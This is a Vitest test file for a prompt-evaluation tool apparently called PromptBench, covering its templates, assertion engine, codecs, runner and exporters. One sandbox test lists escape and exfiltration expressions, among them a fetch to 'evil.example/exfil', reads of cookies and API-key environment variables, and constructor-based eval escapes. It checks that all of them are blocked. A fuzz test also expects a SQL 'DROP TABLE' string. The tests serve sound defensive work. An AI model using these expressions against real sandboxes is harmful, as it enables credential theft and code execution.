import { describe, expect, it } from 'vitest';
import {
  cosineSimilarity,
  evaluateAllAssertions,
  evaluateJsonPathRule,
  evaluateJsExpression,
  evaluateRubricHeuristic,
  extractJson,
  validateJsonSchema,
} from './assertions';
import { parseCsvToTestCases, parseSimpleYaml, parseSuiteText, toYaml } from './codecs';
import { computeDiff, diffStats } from './diff';
import {
  generateCsvReport,
  generateJUnitXmlReport,
  generateMarkdownReport,
  generateSarifReport,
} from './export';
import { generateAdversarialTestCases } from './fuzzer';
import { generatePromptOptimization } from './optimizer';
import {
  clearProviderCache,
  getProviderCacheSize,
  invokeProvider,
  testProviderConnection,
} from './providers';
import { computeRegressionMap, runEvalSuite } from './runner';
import { decodeSuiteFromHash, encodeSuiteToHash } from './share';
import { extractTemplateVariables, lintPromptVariant, renderTemplate } from './template';
import { estimateCostUsd, estimateTokens, formatUsd } from './tokens';
import { DEFAULT_PROVIDERS, PRESET_SUITES } from '../data/presets';
import pkgJson from '../../package.json';
import lockJson from '../../package-lock.json';

describe('Template engine & Prompt Linter', () => {
  it('extracts unique variables and interpolates templates cleanly', () => {
    const vars = extractTemplateVariables('Hello {{ name }}, tier={{tier}} and {{name}}');
    expect(vars).toEqual(['name', 'tier']);
    expect(renderTemplate('Hello {{ name }} ({{tier}})', { name: 'Ada', tier: 'Pro' })).toBe(
      'Hello Ada (Pro)'
    );
  });

  it('preserves unknown placeholders untouched', () => {
    expect(renderTemplate('Hi {{unknown}}', { name: 'Bob' })).toBe('Hi {{unknown}}');
  });

  it('flags undefined variables, empty system prompts, and missing JSON guardrails', () => {
    const issues = lintPromptVariant(
      {
        id: 'v1',
        name: 'test',
        tag: 'dev',
        description: '',
        systemPrompt: 'Return JSON for this user.',
        userTemplate: 'Input: {{missing_var}}',
        createdAt: '',
      },
      [{ id: 't1', name: 'case', tags: [], variables: { ticket: 'hi' }, assertions: [] }]
    );
    expect(issues.some((i) => i.severity === 'error' && i.message.includes('missing_var'))).toBe(true);
    expect(issues.some((i) => i.severity === 'warning' && i.message.includes('JSON'))).toBe(true);
    expect(issues.some((i) => i.severity === 'info' && i.message.includes('ticket'))).toBe(true);
  });
});

describe('13-Rule Assertions Engine & v3.0 Recursive Contracts', () => {
  it('parses raw JSON objects, root JSON arrays, and fenced markdown JSON blocks', () => {
    expect(extractJson('{"a": 1}').ok).toBe(true);

    const arr = extractJson('[{"tool": "search_docs"}, {"tool": "query_metrics"}]');
    expect(arr.ok).toBe(true);
    if (arr.ok) {
      expect(arr.strippedFence).toBe(false);
      expect(Array.isArray(arr.value)).toBe(true);
    }

    const proseArr = extractJson('Here are the items:\n[{"id": 1}, {"id": 2}]\nDone.');
    expect(proseArr.ok).toBe(true);
    if (proseArr.ok) {
      expect(proseArr.strippedFence).toBe(true);
      expect(proseArr.value).toEqual([{ id: 1 }, { id: 2 }]);
    }

    const fenced = extractJson('Sure:\n```json\n{"a": 2}\n```');
    expect(fenced.ok).toBe(true);
    if (fenced.ok) {
      expect(fenced.strippedFence).toBe(true);
      expect(fenced.value).toEqual({ a: 2 });
    }
  });

  it('validates top-level JSON Schema required keys, types, enums, and numeric ranges', () => {
    const schema = {
      required: ['category', 'confidence'],
      properties: {
        category: { type: 'string' as const, enum: ['billing', 'bug'] },
        confidence: { type: 'number' as const, min: 0, max: 1 },
      },
    };
    expect(validateJsonSchema({ category: 'billing', confidence: 0.92 }, schema).valid).toBe(true);
    expect(validateJsonSchema({ category: 'other', confidence: 1.5 }, schema).valid).toBe(false);
  });

  it('validates recursive nested objects, arrays, minItems/maxItems, minLength/maxLength & pattern', () => {
    const nestedSchema = {
      required: ['action', 'calls'],
      properties: {
        action: { type: 'string' as const, minLength: 4, maxLength: 20, pattern: '^[a-z_]+$' },
        calls: {
          type: 'array' as const,
          minItems: 1,
          maxItems: 3,
          items: {
            type: 'object' as const,
            required: ['tool', 'args'],
            properties: {
              tool: { type: 'string' as const, enum: ['query_metrics', 'search_docs'] },
              args: {
                type: 'object' as const,
                required: ['service'],
                properties: {
                  service: { type: 'string' as const, minLength: 2 },
                },
              },
            },
          },
        },
      },
    };

    const goodPayload = {
      action: 'call_tool',
      calls: [{ tool: 'query_metrics', args: { service: 'checkout-api' } }],
    };
    expect(validateJsonSchema(goodPayload, nestedSchema).valid).toBe(true);

    const badEmptyArray = { action: 'call_tool', calls: [] };
    const badRes1 = validateJsonSchema(badEmptyArray, nestedSchema);
    expect(badRes1.valid).toBe(false);
    expect(badRes1.errors.some((e) => e.includes('minItems'))).toBe(true);

    const badNestedItem = {
      action: 'INVALID-UPPER',
      calls: [{ tool: 'delete_account', args: { service: 'x' } }],
    };
    const badRes2 = validateJsonSchema(badNestedItem, nestedSchema);
    expect(badRes2.valid).toBe(false);
    expect(badRes2.errors.some((e) => e.includes('pattern'))).toBe(true);
    expect(badRes2.errors.some((e) => e.includes('calls[0].tool'))).toBe(true);
    expect(badRes2.errors.some((e) => e.includes('calls[0].args.service'))).toBe(true);
  });

  it('evaluates json-path expressions with bracket array indices, negative indices & string operators', () => {
    const data = {
      category: 'billing',
      confidence: 0.91,
      summary: 'Urgent duplicate charge on invoice INV-42',
      meta: { safe: true },
      items: [
        { id: 'first', price: 19.5 },
        { id: 'last', price: 450 },
      ],
    };
    expect(evaluateJsonPathRule(data, 'category == "billing"').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'confidence >= 0.85').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'meta.safe == true').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'items.length == 2').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'items[0].id == "first"').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'items[-1].price >= 400').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'summary startsWith "Urgent"').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'summary endsWith "INV-42"').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'summary matches "INV-\\d+"').passed).toBe(true);
    expect(evaluateJsonPathRule(data, 'items[9].id == "missing"').passed).toBe(false);
  });

  it('evaluates js-eval boolean and numeric scoring expressions safely', () => {
    const out = '{"priority":"high","confidence":0.95}';
    const metrics = { latencyMs: 100, estimatedCostUsd: 0 };
    expect(evaluateJsExpression('json && json.priority === "high"', out, metrics).passed).toBe(true);
    expect(evaluateJsExpression('0.88', out, metrics).score).toBe(88);
    expect(evaluateJsExpression('Object.isFrozen(json)', out, metrics).passed).toBe(true);
    expect(evaluateJsExpression('nonexistent.prop.boom', out, metrics).passed).toBe(false);
  });

  it('blocks dangerous browser, Node, network, and prototype-escape identifiers in js-eval sandbox', () => {
    const out = '{"ok":true}';
    const metrics = { latencyMs: 50, estimatedCostUsd: 0 };
    const maliciousPayloads = [
      'localStorage.getItem("promptbench.v2.providers")',
      'window.location.href',
      'document.cookie',
      'fetch("https://evil.example/exfil")',
      'globalThis.alert(1)',
      'process.env.OPENAI_API_KEY',
      'json.constructor.constructor("return 1")()',
      'json.__proto__',
      'Function("return 1")()',
      'eval("1+1")',
    ];

    for (const expr of maliciousPayloads) {
      const res = evaluateJsExpression(expr, out, metrics);
      expect(res.passed).toBe(false);
      expect(res.score).toBe(0);
      expect(res.message).toContain('Blocked unsafe identifier');
    }
  });

  it('evaluates llm-rubric heuristic judge for citations and hallucination refusal', () => {
    const grounded = evaluateRubricHeuristic(
      'Must cite [Doc 1] and remain concise',
      'Annual plans qualify for a refund within 14 days [Doc 1].'
    );
    expect(grounded.passed).toBe(true);

    const hallucinated = evaluateRubricHeuristic(
      'Must refuse and admit insufficient context without hallucinating',
      'The headquarters is in San Francisco.'
    );
    expect(hallucinated.passed).toBe(false);
  });

  it('computes CJK + Latin cosine similarity accurately', () => {
    const sim = cosineSimilarity('确保 POST /v1/payments 幂等性', '确保 POST /v1/payments 接口具备幂等性');
    expect(sim).toBeGreaterThan(0.75);
  });

  it('evaluates weighted assertion sets across regex, latency, cost, and length rules', () => {
    const res = evaluateAllAssertions(
      [
        { id: '1', type: 'json-valid', weight: 2 },
        { id: '2', type: 'contains', value: 'billing', weight: 1 },
        { id: '3', type: 'not-contains', value: '```', weight: 1 },
        { id: '4', type: 'regex', value: '"confidence":\\s*0\\.9', weight: 1 },
        { id: '5', type: 'max-length', value: 200, weight: 1 },
        { id: '6', type: 'min-length', value: 10, weight: 1 },
        { id: '7', type: 'latency-under', value: 500, weight: 1 },
        { id: '8', type: 'cost-under', value: 0.01, weight: 1 },
      ],
      '{"category":"billing","confidence":0.95}',
      { latencyMs: 210, estimatedCostUsd: 0.0002 }
    );
    expect(res.passed).toBe(true);
    expect(res.score).toBe(100);
  });
});

describe('YAML, CSV & Shareable Permalink Codecs', () => {
  it('round-trips a full EvalSuite through YAML serialization and parsing', () => {
    const original = PRESET_SUITES[1];
    const yaml = toYaml(original);
    expect(yaml).toContain('id: rag-hallucination-guard');
    const parsed = parseSuiteText(yaml);
    expect(parsed.id).toBe(original.id);
    expect(parsed.variants.length).toBe(original.variants.length);
    expect(parsed.testCases.length).toBe(original.testCases.length);
    expect(parsed.variants[1].systemPrompt).toContain('[Doc 1]');
  });

  it('parses multiline YAML block scalars and lists', () => {
    const doc = parseSimpleYaml(`name: Demo\nprompt: |\n  Line one\n  Line two\ntags:\n  - alpha\n  - beta`) as Record<string, unknown>;
    expect(doc.name).toBe('Demo');
    expect(doc.prompt).toBe('Line one\nLine two');
    expect(doc.tags).toEqual(['alpha', 'beta']);
  });

  it('parses RFC-4180 CSV with quoted commas into TestCase records', () => {
    const csv = `name,tags,ticket,tier,must_contain\n"Billing, Urgent",billing;p0,"Charged twice, please help!",Enterprise,billing\nFeature,feature,"Add dark mode",Free,feature`;
    const cases = parseCsvToTestCases(csv);
    expect(cases.length).toBe(2);
    expect(cases[0].name).toBe('Billing, Urgent');
    expect(cases[0].tags).toEqual(['billing', 'p0']);
    expect(cases[0].variables.ticket).toBe('Charged twice, please help!');
    expect(cases[0].assertions[0].value).toBe('billing');
  });

  it('compresses and decodes an EvalSuite via zero-backend #pb= URL hash permalink', async () => {
    const original = PRESET_SUITES[2]; // Agent Tool-Calling suite
    const hash = await encodeSuiteToHash(original);
    expect(hash.startsWith('#pb=')).toBe(true);

    const decoded = await decodeSuiteFromHash(hash);
    expect(decoded).not.toBeNull();
    expect(decoded!.id).toBe(original.id);
    expect(decoded!.name).toBe(original.name);
    expect(decoded!.variants.length).toBe(original.variants.length);
    expect(decoded!.testCases.length).toBe(original.testCases.length);
    expect(await decodeSuiteFromHash('#invalid-hash')).toBeNull();
  });
});

describe('Red-Team Fuzz Generator, Fast LCS Diff & Token Estimator', () => {
  it('generates localized adversarial Red-Team & Unicode boundary test cases', () => {
    const suite = PRESET_SUITES[0];
    const enCases = generateAdversarialTestCases(suite, 'en');
    expect(enCases.length).toBe(3);
    expect(enCases[0].tags).toContain('red-team');
    expect(enCases[0].variables.ticket).toContain('DROP TABLE users');
    expect(enCases[1].assertions.some((a) => a.type === 'not-contains' && a.value === '```')).toBe(true);

    const zhCases = generateAdversarialTestCases(suite, 'zh');
    expect(zhCases[0].name).toContain('[红队]');
  });

  it('trims shared prefix/suffix and computes exact word & line diffs accurately', () => {
    const segs = computeDiff('Return JSON output', 'Return strict raw JSON output only', 'word');
    const stats = diffStats(segs);
    expect(stats.added).toBeGreaterThan(0);
    expect(stats.unchanged).toBeGreaterThan(0);
    const reconstructed = segs
      .filter((s) => s.type !== 'remove')
      .map((s) => s.text)
      .join('');
    expect(reconstructed).toBe('Return strict raw JSON output only');

    // Identical strings fast-path
    const same = computeDiff('exact match', 'exact match', 'word');
    expect(same).toEqual([{ type: 'equal', text: 'exact match' }]);

    // Line-mode multiline diff with shared prefix/suffix
    const lineDiff = computeDiff('line1\nold2\nline3', 'line1\nnew2\nline3', 'line');
    expect(lineDiff.some((s) => s.type === 'remove' && s.text.includes('old2'))).toBe(true);
    expect(lineDiff.some((s) => s.type === 'add' && s.text.includes('new2'))).toBe(true);
  });

  it('estimates CJK & Latin tokens and model costs accurately', () => {
    expect(estimateTokens('Hello world')).toBeGreaterThan(0);
    expect(estimateTokens('大秦御驾巡游评测工作台')).toBeGreaterThan(5);
    expect(estimateCostUsd('qwen2.5:7b', 1000, 500, 'ollama')).toBe(0);
    expect(formatUsd(estimateCostUsd('gpt-4o', 1000, 500, 'openai'))).toBe('$0.0075');
  });
});

describe('Provider Cache, Connection Ping, Agent Suite, Runner & Exporters', () => {
  it('supports deterministic temp=0 response caching and provider connection ping', async () => {
    clearProviderCache();
    expect(getProviderCacheSize()).toBe(0);

    const cachedProvider = { ...DEFAULT_PROVIDERS[0], temperature: 0, useCache: true };
    const first = await invokeProvider({
      provider: cachedProvider,
      systemPrompt: 'Return valid JSON only: {"ok": true}',
      userPrompt: 'Customer_Ticket: Double billed',
      temperature: 0,
      trialSeed: 0,
    });
    expect(first.cached).toBe(false);
    expect(getProviderCacheSize()).toBe(1);

    const second = await invokeProvider({
      provider: cachedProvider,
      systemPrompt: 'Return valid JSON only: {"ok": true}',
      userPrompt: 'Customer_Ticket: Double billed',
      temperature: 0,
      trialSeed: 0,
    });
    expect(second.cached).toBe(true);
    expect(second.output).toBe(first.output);

    const ping = await testProviderConnection(DEFAULT_PROVIDERS[0]);
    expect(ping.ok).toBe(true);
    expect(ping.preview.length).toBeGreaterThan(0);
    clearProviderCache();
  });

  it('propagates cached=true and $0 estimatedCostUsd through runEvalSuite & summaries on cache hits', async () => {
    clearProviderCache();
    const suite = PRESET_SUITES.find((s) => s.id === 'agent-tool-calling')!;
    const cachedProvider = { ...DEFAULT_PROVIDERS[0], useCache: true };

    const firstRun = await runEvalSuite({
      suite,
      providers: [cachedProvider],
      concurrency: 4,
    });
    expect(firstRun.results.every((r) => r.cached === false)).toBe(true);
    expect(firstRun.results.every((r) => r.estimatedCostUsd > 0)).toBe(true);
    expect(firstRun.summaries.every((s) => s.totalCostUsd > 0)).toBe(true);

    const secondRun = await runEvalSuite({
      suite,
      providers: [cachedProvider],
      concurrency: 4,
    });
    expect(secondRun.results.every((r) => r.cached === true)).toBe(true);
    expect(secondRun.results.every((r) => r.estimatedCostUsd === 0)).toBe(true);
    expect(secondRun.summaries.every((s) => s.totalCostUsd === 0)).toBe(true);
    clearProviderCache();
  });

  it('keeps package.json and package-lock.json root dependency specs strictly synchronized for npm ci', () => {
    const rootLock = (lockJson as { packages?: Record<string, { dependencies?: unknown; devDependencies?: unknown }> })
      .packages?.[''];
    expect(rootLock).toBeDefined();
    expect(rootLock?.dependencies).toEqual(pkgJson.dependencies);
    expect(rootLock?.devDependencies).toEqual(pkgJson.devDependencies);
  });

  it('evaluates the 6th preset suite (Agent Tool-Calling & Permission Guardrails) accurately', async () => {
    const agentSuite = PRESET_SUITES.find((s) => s.id === 'agent-tool-calling')!;
    expect(agentSuite).toBeDefined();

    const run = await runEvalSuite({
      suite: agentSuite,
      providers: [DEFAULT_PROVIDERS[0]],
      concurrency: 4,
    });

    const unguarded = run.summaries.find((s) => s.variantId === 'ag-v1')!;
    const guarded = run.summaries.find((s) => s.variantId === 'ag-v2-guarded')!;
    expect(unguarded.passRate).toBe(0);
    expect(guarded.passRate).toBe(100);
  });

  it('runs multi-model arena with streaming callbacks and Pareto badges', async () => {
    const suite = PRESET_SUITES[0];
    const providers = [DEFAULT_PROVIDERS[0], DEFAULT_PROVIDERS[1]];
    let streamedEvents = 0;

    const run = await runEvalSuite({
      suite,
      providers,
      repeatCount: 2,
      concurrency: 4,
      onCellUpdate: (c) => {
        if (c.streaming) streamedEvents++;
      },
    });

    expect(streamedEvents).toBeGreaterThan(0);
    expect(run.results.length).toBe(suite.variants.length * providers.length * suite.testCases.length);
    expect(run.results.every((r) => r.trialsCount === 2)).toBe(true);

    const v3Frontier = run.summaries.find(
      (s) => s.variantId === 'v3-strict-concise' && s.providerId === 'sim-frontier'
    )!;
    const v1Frontier = run.summaries.find(
      (s) => s.variantId === 'v1-baseline' && s.providerId === 'sim-frontier'
    )!;
    expect(v3Frontier.passRate).toBe(100);
    expect(v1Frontier.passRate).toBe(0);
    expect(run.summaries.some((s) => s.badges.includes('best-quality'))).toBe(true);
    expect(run.summaries.some((s) => s.badges.includes('fastest'))).toBe(true);
  });

  it('computes FIXED and REGRESSED deltas against pinned baseline', () => {
    const base = [
      { id: 'c1', variantId: 'v1', testCaseId: 't1', passed: false, score: 40, latencyMs: 300 },
      { id: 'c2', variantId: 'v1', testCaseId: 't2', passed: true, score: 100, latencyMs: 250 },
    ] as Parameters<typeof computeRegressionMap>[0];
    const cur = [
      { id: 'c1', variantId: 'v1', testCaseId: 't1', passed: true, score: 100, latencyMs: 280 },
      { id: 'c2', variantId: 'v1', testCaseId: 't2', passed: false, score: 50, latencyMs: 260 },
    ] as Parameters<typeof computeRegressionMap>[0];

    const map = computeRegressionMap(cur, base);
    expect(map.c1.status).toBe('fixed');
    expect(map.c1.scoreDelta).toBe(60);
    expect(map.c2.status).toBe('regressed');
    expect(map.c2.scoreDelta).toBe(-50);
  });

  it('auto-optimizes failing baseline prompts across both JSON Triage and Agent Tool suites', async () => {
    const suite = PRESET_SUITES[0];
    const provider = DEFAULT_PROVIDERS[0];
    const initialRun = await runEvalSuite({ suite, providers: [provider], concurrency: 4 });

    const suggestion = await generatePromptOptimization({
      suite,
      variant: suite.variants[0],
      results: initialRun.results,
      provider,
    });

    expect(suggestion.rationale.length).toBeGreaterThan(0);
    expect(suggestion.systemPrompt.toLowerCase()).toContain('valid json only');

    const upgradedSuite = {
      ...suite,
      variants: [
        {
          ...suite.variants[0],
          id: 'v-auto',
          systemPrompt: suggestion.systemPrompt,
        },
      ],
    };
    const reRun = await runEvalSuite({ suite: upgradedSuite, providers: [provider], concurrency: 4 });
    expect(reRun.summaries[0].passRate).toBe(100);

    // Also verify auto-optimizer lifts Agent Tool-Calling ag-v1 from 0% -> 100%
    const agentSuite = PRESET_SUITES.find((s) => s.id === 'agent-tool-calling')!;
    const agentInit = await runEvalSuite({ suite: agentSuite, providers: [provider], concurrency: 4 });
    const agentSuggestion = await generatePromptOptimization({
      suite: agentSuite,
      variant: agentSuite.variants[0],
      results: agentInit.results,
      provider,
    });
    const agentUpgraded = {
      ...agentSuite,
      variants: [{ ...agentSuite.variants[0], id: 'ag-auto', systemPrompt: agentSuggestion.systemPrompt }],
    };
    const agentReRun = await runEvalSuite({ suite: agentUpgraded, providers: [provider], concurrency: 4 });
    expect(agentReRun.summaries[0].passRate).toBe(100);
  });

  it('generates valid Markdown, JUnit XML, RFC-4180 CSV, and GitHub SARIF 2.1.0 reports', async () => {
    const suite = PRESET_SUITES[1]; // RAG suite
    const run = await runEvalSuite({ suite, providers: [DEFAULT_PROVIDERS[0]], concurrency: 4 });
    const md = generateMarkdownReport(suite, run.summaries, run.results);
    expect(md).toContain('# PromptBench Report — RAG Grounded Q&A');
    expect(md).toContain('## Variant × Model Leaderboard');

    const xml = generateJUnitXmlReport(suite, run.results);
    expect(xml).toContain('<?xml version="1.0"');
    expect(xml).toContain('<testsuites name="PromptBench"');
    expect(xml).toContain('<testcase ');

    const csv = generateCsvReport(suite, run.results);
    const csvLines = csv.trim().split('\n');
    expect(csvLines[0]).toContain('suite_id,suite_name,test_case_id');
    expect(csvLines.length).toBe(run.results.length + 1);

    const sarifRaw = generateSarifReport(suite, run.results);
    const sarif = JSON.parse(sarifRaw) as {
      version: string;
      runs: Array<{ tool: { driver: { name: string; version: string } }; results: unknown[] }>;
    };
    expect(sarif.version).toBe('2.1.0');
    expect(sarif.runs[0].tool.driver.name).toBe('PromptBench');
    expect(sarif.runs[0].results.length).toBeGreaterThan(0);
  });
});
